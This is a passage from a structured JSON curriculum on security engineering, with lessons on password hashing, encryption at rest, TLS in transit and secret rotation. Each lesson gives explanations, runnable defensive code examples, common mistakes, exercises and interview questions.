        "code": "import { createHash, scryptSync, randomBytes } from \"node:crypto\";\n\nfunction guessesPerSecond(hashFn, count) {\n  const start = process.hrtime.bigint();\n  for (let i = 0; i < count; i++) hashFn(\"guess\" + i);\n  const seconds = Number(process.hrtime.bigint() - start) / 1e9;\n  return Math.round(count / seconds);\n}\n\nconst salt = randomBytes(16);\nconst fast = (text) => createHash(\"sha256\").update(text).digest();\nconst slow = (text) => scryptSync(text, salt, 32, { N: 16384 });\n\nconsole.log(\"sha256 guesses/sec:\", guessesPerSecond(fast, 50000));\nconsole.log(\"scrypt guesses/sec:\", guessesPerSecond(slow, 20));\n\nconst CURRENT_N = 32768;\nfunction needsRehash(stored) {\n  return Number(stored.split(\"$\")[1]) < CURRENT_N;\n}\nconsole.log(\"old record needs rehash:\", needsRehash(\"scrypt$16384$salt$hash\"));\nconsole.log(\"new record needs rehash:\", needsRehash(\"scrypt$32768$salt$hash\"));",
        "explanation": "Measures how many hashes per second each function allows on your own machine, a harmless benchmark: expect several orders of magnitude between SHA-256 and scrypt, and defenders benefit from that gap. The second half shows needsRehash: because cost is stored in the record, you can detect weak records at login and upgrade them. Numbers vary by machine."
      }
    ],
    "howItWorks": "Sign-up: generate a random salt, derive the hash with the chosen algorithm and cost, store `algorithm$cost$salt$hash`. Login: look up the record, parse the parameters, re-derive from the typed password and stored salt, compare in constant time. If it matches and the stored cost is below current policy, re-hash and update the record.",
    "whyItExists": "People reuse weak passwords and databases leak, so the stored form must resist offline guessing. Slow salted hashes turn a stolen table from an instant credential list into a costly, per-user guessing job. The trade-off is login CPU cost; the best alternative is not storing passwords.",
    "whenToUse": "Use a slow password hash whenever your system authenticates users with passwords you store yourself, including internal tools you build for a customer.",
    "whenNotToUse": "Prefer SSO or an identity provider (OIDC, a managed auth service) so you never hold passwords. Do not use this for high-entropy secrets such as API keys or tokens: store a fast hash (SHA-256) of those, since guessing a 256-bit random value is infeasible anyway. Do not use it to encrypt data you must read back.",
    "commonMistakes": [
      "Storing plain text, reversible encryption, or a fast hash such as MD5 or unsalted SHA-256.",
      "Rolling your own scheme (hashing twice, custom salt mixing) instead of using a vetted library and its format.",
      "Using one global salt for everyone; salts must be unique per password.",
      "Comparing hashes with `===`, which is not constant time, or logging the password or hash.",
      "Choosing a cost once and never revisiting it, or setting it so high that login endpoints can be used to exhaust CPU."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Explain in your own words why hash(password) with SHA-256 is bad and what each of salt, cost and pepper adds. Classify: plain text, SHA-256, bcrypt, AES-encrypted. Which are acceptable?"
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the scrypt example with an async version using crypto.scrypt and a function that returns whether a stored hash needs upgrading, and a login function that upgrades it on success."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a small node:http sign-up and login service with in-memory users: hashing, constant-time compare, per-account attempt counter, and a generic \"invalid credentials\" error."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: time login with correct vs incorrect usernames to detect user enumeration, then fix it with a dummy hash. Also load-test login at your cost setting and observe event-loop delay."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page decision record for how your product stores passwords: algorithm, parameters, rotation plan, migration path from legacy hashes, and the case for moving to SSO."
      }
    ],
    "interviewQuestions": [
      {
        "question": "Why not use SHA-256 for passwords?",
        "answer": "It is designed to be fast, so an attacker with a leaked table can test enormous numbers of guesses cheaply. Password hashes like Argon2id, scrypt and bcrypt are intentionally slow and memory-hard, and carry a salt, which makes each guess expensive."
      },
      {
        "question": "What does a salt do, and is it secret?",
        "answer": "It is unique random data per password that makes identical passwords hash differently and kills precomputed tables. It is stored next to the hash and is not secret. A pepper is the secret variant, kept outside the database."
      },
      {
        "question": "You inherit a system storing unsalted MD5. How do you migrate?",
        "answer": "You cannot recover plaintexts, so wrap now: store Argon2id(md5Hash) for everyone, which removes the weak form at rest. On each successful login, re-hash from the real password. Force resets for dormant accounts."
      },
      {
        "question": "How do you choose the cost parameter?",
        "answer": "Benchmark on production hardware and pick the highest setting that keeps a login at tolerable latency (commonly tens to a few hundred ms) under expected concurrency. Store parameters per record, follow current OWASP guidance, and revisit as hardware changes."
      },
      {
        "question": "Should API keys be hashed with bcrypt?",
        "answer": "Usually no. A random 256-bit key cannot be guessed, so a fast hash like SHA-256 is enough and keeps the per-request check cheap. Slow hashes are for low-entropy human-chosen secrets."
      },
      {
        "question": "A customer asks you to \"just email them their forgotten password\". What do you say?",
        "answer": "That is only possible if passwords are stored reversibly, which is unsafe. Offer a time-limited, single-use reset link instead, and where possible propose SSO. Explain that a hash that can be reversed protects nothing in a breach."
      }
    ],
    "keywords": [
      "Argon2id",
      "bcrypt",
      "scrypt",
      "salt",
      "pepper",
      "cost factor",
      "constant-time compare",
      "rainbow table"
    ],
    "relatedTopics": [
      "authentication-vs-authorization",
      "owasp-top-10",
      "secret-rotation",
      "encryption-at-rest"
    ]
  },
  {
    "id": "encryption-at-rest",
    "title": "Encryption at rest",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): protect stored data (disks, databases, backups) with encryption and keys managed separately, and know what it does not cover.",
    "explanation": "**Encryption at rest** means data written to disks, databases, object storage and backups is stored as ciphertext, so someone who steals a drive, snapshot or backup file cannot read it without the **key**. It is one layer next to **encryption in transit** (TLS on the wire). The threat it addresses is physical or storage-level exposure and some compliance requirements; it does **not** stop a hacker who gets valid application credentials, because the database transparently decrypts for them.\n\nLayers, broad to narrow:\n- **Full-disk / volume encryption** (LUKS, BitLocker, cloud block-storage encryption): transparent to everything above, often a single checkbox.\n- **Managed database or bucket encryption** (the database engine or object store encrypts files): same idea, handled by the provider.\n- **Application-level (field-level) encryption**: your code encrypts chosen values (SSNs, tokens) before they reach the database, so even a DBA or a SQL injection reads only ciphertext. Cost: you can no longer search, sort or index those fields normally.\n\n**Key management** is the hard part, not the cipher. Use a key management service (cloud KMS or an HSM) so keys are generated, stored, rotated and audited outside your data store, with access controlled by IAM and logged. Standard pattern, **envelope encryption**: a **data key** encrypts the data; a **master key** in the KMS \"wraps\" the data key, which is stored beside the data. Rotating the master key re-wraps small keys, not terabytes.\n\nUse an **authenticated** mode such as AES-256-GCM: it encrypts and detects tampering. Use a **unique nonce/IV per encryption** (reuse under GCM is catastrophic), never invent your own scheme, and bind ciphertext to its record with **associated data** (row or tenant id).\n\n**What actually goes wrong in production:**\n1. **Key stored next to the data** (in the same repo, config table or bucket): encryption in name only. Fix: keys in a KMS, access via a role, separate accounts for key and data where practical.\n2. **A lost or deleted key means permanent data loss**, backups included. Fix: managed KMS with deletion waiting periods and a tested restore.\n3. **Ciphertext silently swapped or truncated** and accepted because decryption is unauthenticated. Fix: AEAD with associated data; treat decryption failure as a security event.",
    "analogy": "Locking valuables in a safe, with the combination kept in a different building under its own guard. A thief who carries off the safe gets nothing, but a burglar who is handed the combination by an employee walks right in.",
    "examples": [
      {
        "title": "Encrypt and decrypt a value with AES-256-GCM (runnable with node)",
        "language": "javascript",
        "code": "import { randomBytes, createCipheriv, createDecipheriv } from \"node:crypto\";\n\nconst key = randomBytes(32);\n\nfunction encrypt(text) {\n  const iv = randomBytes(12);\n  const cipher = createCipheriv(\"aes-256-gcm\", key, iv);\n  const data = Buffer.concat([cipher.update(text, \"utf8\"), cipher.final()]);\n  return { iv, data, tag: cipher.getAuthTag() };\n}\n\nfunction decrypt({ iv, data, tag }) {\n  const decipher = createDecipheriv(\"aes-256-gcm\", key, iv);\n  decipher.setAuthTag(tag);\n  return Buffer.concat([decipher.update(data), decipher.final()]).toString(\"utf8\");\n}\n\nconst stored = encrypt(\"card ending 4242\");\nconsole.log(stored.data.toString(\"hex\"));\nconsole.log(decrypt(stored));\nconsole.log(encrypt(\"card ending 4242\").data.equals(stored.data));",
        "explanation": "Primitives only: the key is an in-memory buffer, so real systems fetch it from a KMS. The same text encrypts differently each time because the IV is fresh.",
        "walkthrough": [
          {
            "code": "const key = randomBytes(32);",
            "explanation": "A 256-bit key from a secure random source. In production this comes from a KMS or a wrapped data key, never a constant in code."
          },
          {
            "code": "const iv = randomBytes(12);",
            "explanation": "A fresh 12-byte nonce for every encryption. Reusing it under the same key breaks GCM's security."
          },
          {
            "code": "const data = Buffer.concat([cipher.update(...), cipher.final()]);",
            "explanation": "The ciphertext. Store iv, data and tag together; none are secret."
          },
          {
            "code": "decipher.setAuthTag(tag);",
            "explanation": "A wrong tag makes decryption throw instead of returning garbage."
          }
        ]
      },
      {
        "title": "Failure case: envelope encryption, row binding and tamper detection (runnable with node)",
        "language": "javascript",
        "code": "import { randomBytes, createCipheriv, createDecipheriv } from \"node:crypto\";\n\nconst masterKey = randomBytes(32);\nfunction seal(key, plaintext, aad) {\n  const iv = randomBytes(12);\n  const cipher = createCipheriv(\"aes-256-gcm\", key, iv);\n  cipher.setAAD(Buffer.from(aad));\n  const data = Buffer.concat([cipher.update(plaintext), cipher.final()]);\n  return { iv, data, tag: cipher.getAuthTag() };\n}\nfunction open(key, { iv, data, tag }, aad) {\n  const decipher = createDecipheriv(\"aes-256-gcm\", key, iv);\n  decipher.setAAD(Buffer.from(aad));\n  decipher.setAuthTag(tag);\n  return Buffer.concat([decipher.update(data), decipher.final()]);\n}\nfunction encryptRow(id, text) {\n  const dataKey = randomBytes(32);\n  const wrappedKey = seal(masterKey, dataKey, \"key:\" + id);\n  return { id, wrappedKey, body: seal(dataKey, Buffer.from(text), \"row:\" + id) };\n}\nfunction decryptRow(row) {\n  const dataKey = open(masterKey, row.wrappedKey, \"key:\" + row.id);\n  return open(dataKey, row.body, \"row:\" + row.id).toString();\n}\nconst row = encryptRow(1, \"salary 90000\");\nconsole.log(decryptRow(row));\ntry { decryptRow({ ...row, id: 2 }); } catch (error) { console.log(\"moved to another row:\", error.message); }\nrow.body.data[0] ^= 1;\ntry { decryptRow(row); } catch (error) { console.log(\"tampered:\", error.message); }",
        "explanation": "A per-row data key is wrapped by a master key (standing in for a KMS key), and associated data ties ciphertext to its row id. Moving it to another row, or flipping one bit, makes decryption throw."
      }
    ],
    "howItWorks": "Write: get a data key from the KMS, encrypt the record with AES-GCM using a fresh IV and the row id as associated data, store `wrappedKey + iv + ciphertext + tag`. Read: have the KMS unwrap the key (an IAM-checked, audited call), decrypt, and verify the tag.",
    "whyItExists": "Storage gets lost, stolen and copied into backups, and regulations such as PCI DSS and HIPAA expect stored sensitive data to be protected. The trade-off is key management and lost queryability; for the most sensitive data the alternative is not storing it, or tokenising it.",
    "whenToUse": "Turn on volume, database and bucket encryption everywhere by default, since it is cheap. Add field-level envelope encryption for especially sensitive values (government ids, payment data, health records) or when different tenants need different keys.",
    "whenNotToUse": "Do not rely on it against application-level attackers or SQL injection, since the service decrypts for them; use authorization, tenant isolation and least privilege. Avoid field-level encryption on fields you must search or join on unless you design for it (for example a separate blind index); and avoid it where a managed feature is sufficient, as bespoke crypto is risky.",
    "commonMistakes": [
      "Keeping the key in the same database, repository or bucket as the data, or committing it to source control.",
      "Reusing an IV/nonce with the same key under GCM, or using a counter or timestamp that can repeat across processes.",
      "Using unauthenticated modes (ECB, plain CBC) or ignoring decryption failures.",
      "No key rotation, recovery or restore test; a deleted key is unrecoverable data.",
      "Believing \"encrypted at rest\" covers insider or application-level access."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Draw where data is plaintext vs ciphertext across: browser to API, API memory, database file, snapshot, laptop dump. Mark which control covers each."
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the AES-GCM example to encrypt a JSON object with associated data of a tenant id, and print what happens when decrypted with another tenant id."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a file-backed encrypted notes store with per-note data keys, a master key from an environment variable, and a rotate command that only re-wraps."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: swap ciphertexts between rows, truncate the tag, delete the master key and attempt a restore; research what IV reuse leaks. Record each outcome."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page decision record: which data classes get volume, database or field-level encryption, where keys live, who can use them, rotation, and backup recovery."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What does encryption at rest protect against, and what does it not?",
        "answer": "It protects stored data from someone obtaining disks, snapshots or backup files without the key. It does not protect against an attacker or insider using valid application or database credentials, or injection, since the system decrypts transparently."
      },
      {
        "question": "What is envelope encryption and why use it?",
        "answer": "A data key encrypts the data, and a master key in a KMS wraps the data key, which is stored beside the data. It keeps the master key out of your systems, makes rotation cheap (re-wrap small keys), and allows per-tenant or per-record keys with audited access."
      },
      {
        "question": "Why AES-GCM rather than AES-CBC?",
        "answer": "GCM is authenticated: it detects modification and truncation, so tampered data fails to decrypt. CBC alone provides confidentiality only and, used carelessly, enables padding-oracle style attacks. GCM needs a unique nonce for every encryption under one key."
      },
      {
        "question": "A customer's auditor asks if their data is encrypted at rest. How do you answer?",
        "answer": "State which layers apply (volume, database, bucket, backups, field-level), who manages the keys, rotation and access logging. Offer evidence such as IaC or config, and be honest about gaps."
      },
      {
        "question": "Someone deleted the KMS key. What happens?",
        "answer": "Everything wrapped by it, backups included, is unreadable. Use deletion waiting periods, restricted delete rights and restore drills."
      },
      {
        "question": "Field-level encryption broke search on an email column. Options?",
        "answer": "Store an HMAC of the normalised email as a separate blind index for equality lookups. Range and partial search are not supported; reconsider whether the field needs field-level encryption."
      }
    ],
    "keywords": [
      "AES-256-GCM",
      "KMS",
      "envelope encryption",
      "data key",
      "nonce/IV",
      "associated data",
      "key rotation",
      "AEAD"
    ],
    "relatedTopics": [
      "encryption-in-transit",
      "secret-rotation",
      "data-privacy",
      "password-hashing",
      "tenant-isolation"
    ]
  },
  {
    "id": "encryption-in-transit",
    "title": "Encryption in transit",
    "level": "beginner",
    "description": "Phase 7 (Security engineering): encrypt data as it moves between clients, services and databases, and verify who is on the other end.",
    "explanation": "**Encryption in transit** protects data while it moves over a network. The standard is **TLS** (Transport Layer Security, the protocol behind HTTPS). Without it, anyone on the path (Wi-Fi, an ISP, a compromised router, another workload in a shared network) can read or change the traffic. TLS gives three guarantees: **confidentiality** (nobody can read it), **integrity** (nobody can alter it unnoticed) and **authentication** (you are talking to the real server).\n\nThe third guarantee is the one people lose. Authentication comes from a **certificate**: a signed statement \"this public key belongs to `api.example.com`\", issued by a **certificate authority** (CA) your client already trusts. A client must check the chain of signatures up to a trusted CA, the **hostname** against the certificate, and the **expiry date**. Encryption with no verification only hides the traffic from bystanders; an attacker in the middle simply presents their own certificate.\n\nWhere to apply it, as a forward deployed engineer: public endpoints (HTTPS plus redirect, and HSTS so browsers stop trying HTTP), **internal traffic** (service to service, app to database, app to Redis or queue, since \"inside the VPC\" is not a trust boundary), and webhooks you send to customers (require `https://` URLs). **mTLS** (mutual TLS) also makes the client present a certificate, commonly used between internal services or for high-trust partner integrations. Commonly you allow only TLS 1.2 and 1.3.\n\n**What actually goes wrong in production**\n- *Expired certificate*: renewal was manual or the ACME job silently failed, and every client starts erroring at once. Automate renewal, alert at 21 and 7 days, and monitor the real endpoint, not just the renewal job.\n- *Verification switched off*: someone sets `rejectUnauthorized: false` or `verify=False` to get past a self-signed or internal-CA error and ships it. Fix it by adding the internal CA to the trust store, never by disabling checks; grep for these flags in review.\n- *Customer proxy or private CA*: a corporate TLS-inspecting proxy re-signs traffic and your client rejects it. Support a configurable CA bundle.",
    "analogy": "A sealed, tamper-evident envelope plus checking the sender's ID: sealing keeps it private, the ID check makes sure you did not hand the letter to an impostor.",
    "examples": [
      {
        "title": "Hostname verification against a certificate",
        "code": "const tls = require(\"node:tls\");\nconst cert = {\n  subject: { CN: \"api.example.com\" },\n  subjectaltname: \"DNS:api.example.com, DNS:*.internal.example.com\",\n};\nfor (const host of [\"api.example.com\", \"db.internal.example.com\", \"evil.example.net\", \"a.b.internal.example.com\"]) {\n  const problem = tls.checkServerIdentity(host, cert);\n  console.log(host.padEnd(26), problem ? \"REJECT: \" + problem.reason : \"ok\");\n}",
        "explanation": "Runs offline: it feeds a hand-made certificate description to Node's own hostname check, the same function the TLS client calls after the handshake. A match on the exact name or a single-label wildcard passes; everything else is rejected. A wildcard covers one label only, so `a.b.internal.example.com` fails.",
        "walkthrough": [
          {
            "code": "const tls = require(\"node:tls\");",
            "explanation": "Node's TLS module exposes `checkServerIdentity`, the real check run on every verified connection."
          },
          {
            "code": "subjectaltname: \"DNS:api.example.com, DNS:*.internal.example.com\"",
            "explanation": "Modern clients match against the Subject Alternative Names list. The older `CN` field is only a fallback."
          },
          {
            "code": "problem ? \"REJECT: \" + problem.reason : \"ok\"",
            "explanation": "A rejection means the connection must be dropped. Never catch this and continue."
          },
          {
            "code": "\"a.b.internal.example.com\"",
            "explanation": "Two labels under the wildcard: rejected."
          }
        ]
      },
      {
        "title": "Failure case: a server that does not speak TLS",
        "language": "python",
        "code": "import socket\nimport ssl\nimport threading\nserver = socket.socket()\nserver.bind((\"127.0.0.1\", 0))\nserver.listen(1)\nport = server.getsockname()[1]\ndef plain_server():\n    conn, _ = server.accept()\n    conn.recv(1024)\n    conn.sendall(b\"HTTP/1.1 200 OK\\r\\n\\r\\nhello in plaintext\")\n    conn.close()\nthreading.Thread(target=plain_server, daemon=True).start()\ncontext = ssl.create_default_context()\ncontext.minimum_version = ssl.TLSVersion.TLSv1_2\nprint(\"verify_mode:\", context.verify_mode.name, \"| check_hostname:\", context.check_hostname)\ntry:\n    with socket.create_connection((\"127.0.0.1\", port), timeout=3) as raw:\n        with context.wrap_socket(raw, server_hostname=\"localhost\") as secure:\n            print(secure.recv(100))\nexcept (ssl.SSLError, ConnectionError, OSError) as error:\n    print(\"refused, no plaintext fallback:\", type(error).__name__)",
        "explanation": "A local server answers in plain text. The default Python context (certificate required, hostname checked, TLS 1.2 minimum) refuses the connection instead of falling back, so the plaintext reply is never read. This is the desired behaviour: a TLS client that quietly downgrades is worse than one that fails loudly. Runs fully on localhost."
      }
    ],
    "howItWorks": "A TLS 1.3 connection, simplified: the client sends a hello with the versions and ciphers it supports and a key share. The server answers with its own key share and its **certificate chain**. Both sides derive the same session keys using an ephemeral key exchange, so a later theft of the server's private key does not decrypt recorded traffic (**forward secrecy**). The client validates the chain and hostname, then both switch to symmetric encryption for the data, which is fast.",
    "whyItExists": "Networks are shared, and IP carries no secrecy or identity. TLS lets two parties with no prior shared secret establish a private, authenticated channel using public-key cryptography and a CA system. The alternative, application-layer encryption of payloads only, leaves headers and metadata exposed and does not authenticate the endpoint.",
    "whenToUse": "Always, for anything crossing a network, including internal hops and database connections to managed services. Add mTLS when the server must know which service or partner is calling and a bearer token alone is too weak, or when policy requires it.",
    "whenNotToUse": "Do not rely on TLS alone for data you must protect from the server operator or from stored copies: that is encryption at rest or end-to-end encryption. Skip mTLS on simple public APIs where API keys or OAuth fit.",
    "commonMistakes": [
      "Disabling verification (`rejectUnauthorized: false`, `verify=False`, `curl -k`) to silence a certificate error and leaving it in production.",
      "Encrypting only the edge and sending database or cache traffic in plaintext because \"it is a private network\".",
      "Letting a certificate expire because renewal was a calendar reminder; monitor the live endpoint's expiry.",
      "Allowing old protocol versions (SSLv3, TLS 1.0 and 1.1) or weak ciphers for a legacy client without a written exception.",
      "Forgetting to redirect HTTP to HTTPS or to set HSTS, so the first request of a session can still be intercepted."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Draw the TLS handshake and label which step gives confidentiality, which gives integrity and which gives authentication. Then explain why encryption without certificate verification is still vulnerable."
      },
      {
        "difficulty": "Medium",
        "prompt": "Use `openssl s_client -connect example.com:443 -servername example.com` (or Python `ssl`) to print a site's certificate subject, SAN list, issuer and expiry date. Write a small script that warns if the expiry is under 21 days."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: put a reverse proxy in front of a small API with HTTPS using a locally generated CA, redirect HTTP to HTTPS, add HSTS, and make a client call it with the CA added to its trust store (not with verification off)."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: test a client against an expired certificate, a wrong-hostname certificate, a self-signed certificate and a plain-HTTP port. For each, confirm the client fails closed and the error message is actionable."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page runbook for certificate expiry: where certificates live, who renews them, the alert thresholds, how to renew by hand, how to check the live endpoint, and how to roll back a bad certificate."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What does TLS guarantee, and what does it not?",
        "answer": "It gives confidentiality, integrity and server authentication (and client authentication with mTLS) for data in motion between two endpoints. It does not protect data once it is decrypted at the endpoint, does not hide that a connection happened or its size and timing, and does not prove the server is trustworthy, only that it owns the certificate for that name."
      },
      {
        "question": "A developer gets a certificate error calling an internal service and sets verify to false. What do you do?",
        "answer": "Revert it and find the cause: usually the internal CA is missing from the client's trust store, or the name in the certificate does not match the host used. Add the CA bundle or fix the name."
      },
      {
        "question": "Why encrypt traffic inside a VPC?",
        "answer": "Because the internal network is not a trust boundary: a compromised host, a misconfigured peer or a shared tenant network can sniff or tamper with it. Encryption limits the blast radius, and compliance regimes commonly require it."
      },
      {
        "question": "Explain the difference between TLS termination at the load balancer and end-to-end TLS.",
        "answer": "With termination the balancer decrypts and forwards plain HTTP, which simplifies certificates and allows L7 routing but exposes traffic inside the network. End-to-end (or re-encryption) keeps traffic encrypted to the backend, at the cost of certificates on every service."
      },
      {
        "question": "Production started failing at 03:00 with certificate errors. How do you triage?",
        "answer": "Check the certificate expiry on the live endpoint first, since expiry is the commonest cause. If valid, check whether the chain is complete (a missing intermediate), whether a recent deploy swapped certificates, and whether clients' clocks or trust stores changed."
      },
      {
        "question": "When would you pick mTLS over API keys?",
        "answer": "When the client identity must be strongly bound to a key that is never sent over the wire and both sides are managed, such as service-to-service calls or regulated partner integrations. API keys are simpler for public developer APIs."
      }
    ],
    "relatedTopics": [
      "tls-and-certificates",
      "encryption-at-rest",
      "secret-rotation",
      "secure-api-design"
    ],
    "keywords": [
      "TLS",
      "HTTPS",
      "HSTS",
      "mTLS",
      "certificates",
      "forward secrecy"
    ]
  },
  {
    "id": "secret-rotation",
    "title": "Secret rotation",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): replace keys, tokens and passwords on a schedule and after a leak, without downtime.",
    "explanation": "A **secret** is any value that grants access: API keys, database passwords, signing keys, webhook secrets, OAuth client secrets. **Rotation** means replacing it with a new value and retiring the old one. It limits the useful life of a stolen secret, and, just as important, proves that you *can* change it. A secret nobody dares rotate is a liability because nobody knows what breaks.\n\nThe core difficulty is that producer and consumers change at different moments. If you swap the value in one step, everyone still holding the old one fails. So rotation is a **multi-phase overlap**:\n1. **Create** the new secret (v2) alongside v1.\n2. **Accept both**: verifiers trust v1 and v2.\n3. **Switch signers/clients** to v2 and watch usage of v1 fall.\n4. **Retire** v1 only when metrics show no use and any tokens it signed have expired.\n5. **Delete** it and record the rotation.\n\nTwo patterns make this cheap. **Key ids** (`kid`): every signature or token names which key made it, so a verifier looks up the right one without trying all. **Two-slot credentials**: services such as databases or API providers commonly allow two active keys per account precisely for this. Better still, replace long-lived secrets with **short-lived credentials** (cloud IAM roles, OIDC tokens, dynamic database users) that expire on their own; then rotation is automatic.",
    "analogy": "Changing the locks while the old key keeps working for a few days, then collecting the old keys and checking nobody still needs one.",
    "examples": [
      {
        "title": "Verifying with old and new secret during the overlap",
        "code": "const crypto = require(\"node:crypto\");\nconst sign = (secret, body) => crypto.createHmac(\"sha256\", secret).update(body).digest();\nfunction verify(secrets, body, signature) {\n  return secrets.some((secret) => {\n    const expected = sign(secret, body);\n    return expected.length === signature.length && crypto.timingSafeEqual(expected, signature);\n  });\n}\nconst oldSecret = \"secret-v1\";\nconst newSecret = \"secret-v2\";\nconst body = '{\"event\":\"invoice.paid\"}';\nconst sentWithOld = sign(oldSecret, body);\nconst sentWithNew = sign(newSecret, body);\nconsole.log(\"before rotation:\", verify([oldSecret], body, sentWithOld));\nconsole.log(\"overlap, old sender:\", verify([newSecret, oldSecret], body, sentWithOld));\nconsole.log(\"overlap, new sender:\", verify([newSecret, oldSecret], body, sentWithNew));\nconsole.log(\"after retiring old:\", verify([newSecret], body, sentWithOld));\nconsole.log(\"after retiring old, new sender:\", verify([newSecret], body, sentWithNew));",
        "explanation": "A webhook-style HMAC signature is checked against a list of accepted secrets. During the overlap both senders pass; once the old secret is removed, only the new one does. Runs with `node`.",
        "walkthrough": [
          {
            "code": "const sign = (secret, body) => crypto.createHmac(\"sha256\", secret).update(body).digest();",
            "explanation": "An HMAC proves the sender knew the secret without sending it."
          },
          {
            "code": "return secrets.some((secret) => {",
            "explanation": "The verifier takes a list of accepted secrets instead of one. That list is the whole overlap mechanism."
          },
          {
            "code": "crypto.timingSafeEqual(expected, signature)",
            "explanation": "Compares in constant time so response timing does not leak how many bytes matched."
          },
          {
            "code": "verify([newSecret, oldSecret], body, sentWithOld)",
            "explanation": "During the overlap a sender still using v1 keeps working while others move to v2."
          },
          {
            "code": "verify([newSecret], body, sentWithOld)",
            "explanation": "After retirement v1 signatures are rejected."
          }
        ]
      },
      {
        "title": "Failure case: retiring a key while tokens signed with it are still live",
        "language": "python",
        "code": "import hashlib\nimport hmac\nTOKEN_TTL_SECONDS = 900\nkeys = {\"v1\": {\"secret\": b\"alpha\", \"state\": \"active\"}}\ndef sign(kid, payload):\n    return kid, hmac.new(keys[kid][\"secret\"], payload, hashlib.sha256).hexdigest()\ndef verify(kid, payload, signature):\n    entry = keys.get(kid)\n    if entry is None:\n        return False\n    expected = hmac.new(entry[\"secret\"], payload, hashlib.sha256).hexdigest()\n    return hmac.compare_digest(expected, signature)\ndef retire(kid, seconds_since_demoted):\n    if seconds_since_demoted < TOKEN_TTL_SECONDS:\n        raise RuntimeError(f\"{kid} may still sign live tokens, wait {TOKEN_TTL_SECONDS - seconds_since_demoted}s\")\n    del keys[kid]\nkid, signature = sign(\"v1\", b\"user=42\")\nkeys[\"v2\"] = {\"secret\": b\"bravo\", \"state\": \"active\"}\nkeys[\"v1\"][\"state\"] = \"verify-only\"\nprint(\"old token during overlap:\", verify(kid, b\"user=42\", signature))\ntry:\n    retire(\"v1\", seconds_since_demoted=60)\nexcept RuntimeError as error:\n    print(\"retire blocked:\", error)\nretire(\"v1\", seconds_since_demoted=900)\nprint(\"old token after retire:\", verify(kid, b\"user=42\", signature))\nnew_kid, new_signature = sign(\"v2\", b\"user=42\")\nprint(\"new token:\", verify(new_kid, b\"user=42\", new_signature))",
        "explanation": "Each key has a version id and a state. Demoting v1 to verify-only keeps issued tokens valid; `retire` refuses to delete it until a full token lifetime has passed. The 60 second attempt is blocked, the 900 second one succeeds and the old token then fails by design. Runs with `python3`."
      }
    ],
    "howItWorks": "A rotation system has four moving parts: a **store** holding versions of each secret (with states such as active, verify-only, retired), a **distribution path** that gets the value to workloads (environment at start, mounted file, or a fetch at runtime), **consumers** that can hold more than one version, and **telemetry** that shows which version each caller used.",
    "whyItExists": "Secrets leak through logs, repos, laptops, departing employees and vendors, usually without anyone noticing. A secret that never changes stays valid for the attacker indefinitely. Rotation bounds the damage window; the alternative, relying on never leaking, is not a plan.",
    "whenToUse": "Rotate on a schedule suited to the risk (commonly 30 to 90 days for passwords and API keys, less often if short-lived credentials are not an option), immediately after a suspected leak, and when someone with access leaves. Prefer short-lived credentials when the platform supports them.",
    "whenNotToUse": "Do not build elaborate rotation machinery for a secret that can be removed instead: use IAM roles or OIDC rather than a stored key.",
    "commonMistakes": [
      "Replacing a secret in one step with no overlap, causing an outage for every consumer that has not picked up the new value.",
      "Never testing rotation until a real incident, then discovering nobody knows where the secret is used.",
      "Caching the secret in memory for the life of the process so rotation needs a restart nobody scheduled.",
      "Retiring the old key without checking usage metrics or the longest lifetime of tokens it signed.",
      "Leaving secrets in `.env` files, CI logs, chat messages and git history, so the old value stays exposed after rotation."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "List the phases of a zero-downtime rotation and state, for each phase, which side (signer or verifier) changes. Explain why verifiers must be updated before signers."
      },
      {
        "difficulty": "Medium",
        "prompt": "Implement a small token signer and verifier with key ids and a key store holding two keys. Add a `rotate()` function that adds a new key, switches signing, and leaves the old one verify-only."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: an API with a webhook signing secret per customer. Add a `/rotate-secret` endpoint that creates a second secret, shows it once, and keeps both valid for 24 hours."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: rotate while a worker holds a cached credential, retire a key while old tokens are live, and simulate a leak where you must revoke immediately. Record what failed, how you noticed, and what alert would have caught it."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write the rotation runbook for one real secret: where it lives, who owns it, how often it rotates, the exact steps and verification, the emergency leak procedure, and how to confirm no copy of the old value remains."
      }
    ],
    "interviewQuestions": [
      {
        "question": "How do you rotate a database password without downtime?",
        "answer": "Create the new credential while the old one still works (a second user, or a two-slot account), roll it out to every consumer, verify connections succeed and watch the old user's session count, then drop the old credential. Dynamic or short-lived database credentials avoid the problem."
      },
      {
        "question": "What is a key id and why does it help?",
        "answer": "A key id is a label stored in each signature or token that names the key used. The verifier looks up that exact key rather than trying them all, which supports overlap between versions and makes it easy to measure which versions are still in use before retiring one."
      },
      {
        "question": "A secret was pasted in a public repo an hour ago. What now?",
        "answer": "Treat it as compromised: revoke or rotate it immediately without waiting for an overlap, since the leak outweighs a few failed requests. Then review logs for use of that value, rewrite or ignore the commit (removing it from history does not un-leak it), find how it got there, and add secret scanning to prevent a repeat."
      },
      {
        "question": "Why prefer short-lived credentials to rotated long-lived ones?",
        "answer": "Short-lived credentials expire by themselves, so a stolen one is useful only briefly and no rotation job can fail. The cost is a token-issuing dependency and clients that refresh correctly."
      },
      {
        "question": "How do you know it is safe to retire the old key?",
